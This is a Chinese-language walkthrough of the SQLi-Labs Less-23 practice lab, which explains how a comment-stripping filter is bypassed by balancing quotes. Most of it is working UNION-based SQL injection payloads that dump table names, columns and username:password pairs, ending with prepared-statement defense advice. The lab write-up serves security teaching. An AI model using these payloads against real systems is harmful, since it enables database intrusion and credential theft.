# SQLi-Labs Less-23 注释符过滤绕过 通关笔记

> 前 22 关，`--` 和 `#` 是你的好帮手。
>
> **L23 把它们全删了。**
>
> 没有注释，就得用别的办法"堵住"后面那句话。

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-23 (Error Based - Strip comments) |
| 地址 | `http://localhost/sqli-labs/Less-23/` |
| 参数 | GET `id` |
| 类型 | 字符型 + 单引号 |
| 过滤 | **删掉 `#` 和 `--`** |
| 回显位 | ✅ 有 |

---

## 二、后台代码

```php
$id = $_GET['id'];

// 过滤注释
$reg  = "/#/";
$reg1 = "/--/";
$replace = "";
$id = preg_replace($reg,  $replace, $id);   // 删除 #
$id = preg_replace($reg1, $replace, $id);   // 删除 --

$sql = "SELECT * FROM users WHERE id='$id' LIMIT 0,1";
```

### 2.1 被删掉的东西

| 输入 | 实际拼进去 |
| --- | --- |
| `1' --+` | `1' +` |
| `1' #` | `1' ` |
| `1' -- -` | `1'  -` |

**注释完全失效。**

### 2.2 那怎么办

**不能注释，就要"让后面的部分自然合法"。**

**看模板：**

```sql
WHERE id='$id' LIMIT 0,1
```

**最后有一个 `'` 和 `LIMIT 0,1`。**

**你需要把那个 `'` 配对掉。**

---

## 三、我的解题步骤

### 步骤 1：用 `or '1'='1` 配对

```
?id=1' or '1'='1
```

**拼出来：**

```sql
WHERE id='1' or '1'='1' LIMIT 0,1
        └┬┘    └──┬──┘ └┬┘
        你        你     模板的
```

**引号数量：6 个，正好配对。**

**实测返回：**

```
Your Login name:Dumb
Your Password:Dumb
```

### 步骤 2：union 注入

**注意：不能注释，所以 union 后面也要配对。**

```
?id=-1' union select 1,2,3 and '1'='1
```

**拼出来：**

```sql
WHERE id='-1' union select 1,2,3 and '1'='1' LIMIT 0,1
```

**实测：**

```
Your Login name:2
Your Password:1
```

### 步骤 3：爆库名

```
?id=-1' union select 1,database(),3 and '1'='1
```

**实测：**

```
Your Login name:security
```

### 步骤 4：爆表名

```
?id=-1' union select 1,group_concat(table_name),3
from information_schema.tables where table_schema=database() and '1'='1
```

**实测：**

```
Your Login name:emails,referers,uagents,users
```

### 步骤 5：爆字段

```
?id=-1' union select 1,group_concat(column_name),3
from information_schema.columns
where table_name='users' and table_schema=database() and '1'='1
```

**实测：**

```
Your Login name:id,username,password
```

### 步骤 6：爆数据

```
?id=-1' union select 1,group_concat(username,0x3a,password),3
from users where '1'='1
```

**实测：**

```
Dumb:Dumb,Angelina:I-kill-you,...,admin4:admin4
```

---

## 四、原理分析

### 4.1 为什么不能用 `or '1'='1` 乱塞

**我第一次在爆表时写了：**

```
... where table_schema=database() or '1'='1
```

**结果拖出了 `information_schema` 里所有表**（CHARACTER_SETS、COLLATIONS……）。

**因为 `where ... or '1'='1'` 恒真。**

**正确写法是 `and '1'='1`——只用来配平引号，不改变条件。**

| 写法 | 效果 |
| --- | --- |
| `or '1'='1` | 条件恒真，拖全库 |
| **`and '1'='1`** | 条件不变，**只配平引号** |

### 4.2 注释被删了，靠什么"收尾"

**靠"再写一个引号"把模板的引号配平。**

```sql
WHERE id='...' LIMIT 0,1
         ↑
    模板最后有个引号
```

**你输入里再带一个 `'`，两个就配对了：**

```
id='1' or '1'='1'
      ↑↑        ↑
```

**具体做法：**

- 简单场景：结尾写 `or '1'='1`
- union 场景：结尾写 `and '1'='1`

### 4.3 为什么 `and '1'='1'` 不改变结果

```sql
WHERE 真实条件 AND '1'='1'
```

**`'1'='1'` 恒真，所以 `A AND true = A`。**

**条件不变，但引号被消耗掉了。**

---

## 五、过滤绕过思路

### 5.1 这关只删了注释符

| 过滤 | 绕过 |
| --- | --- |
| 删 `#` | 不用 `#` |
| 删 `--` | 不用 `--` |
| **但没删 `'`** | **用引号配平** |

### 5.2 通用的"无注释"打法

| 场景 | 收尾写法 |
| --- | --- |
| 简单判断 | `or '1'='1` |
| union 查询 | `and '1'='1` |
| 有 `LIMIT` | 需要配平最后那个 `'` |

### 5.3 如果引号也被过滤了呢

**那就要考虑：**

- 宽字节注入（`%df'`）—— L32
- 十六进制字符串（`0x...`）
- `char()` 函数

---

## 六、踩坑

### 坑 1：还在用 `--+` 和 `#`

**会被删掉，SQL 直接报错。**

### 坑 2：用 `or '1'='1` 拖数据

**会拖出整个 information_schema。**

**用 `and '1'='1`。**

### 坑 3：忘了配平引号

**不配平 → 语法错误。**

### 坑 4：`and` 放在错误位置

**`from users and '1'='1` 是错的（`and` 不能直接跟在表名后）。**

**要写 `from users where '1'='1`。**

---

## 七、防御

### 7.1 过滤注释不是防御

**这关本身就是证据：删了注释，照样能注入。**

**黑名单永远可以绕过。**

### 7.2 预编译才是根本

```php
$stmt = $mysqli->prepare("SELECT * FROM users WHERE id=? LIMIT 0,1");
$stmt->bind_param('s', $id);
$stmt->execute();
```

**`'1'='1'` 在这里只是一个字符串，不会变成条件。**

---

## 八、总结

| 要点 | 内容 |
| --- | --- |
| 过滤 | `#`、`--` 被删 |
| 对策 | **用引号配平代替注释** |
| 简单收尾 | `or '1'='1` |
| union 收尾 | `and '1'='1` |
| 结果 | 14 条账号密码 |

**一句话**：

> **注释只是"偷懒的收尾方式"。**
> **注释被删了，就老老实实把引号配对。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [OWASP: SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
- [MySQL: 运算符优先级](https://dev.mysql.com/doc/refman/8.0/en/operator-precedence.html)
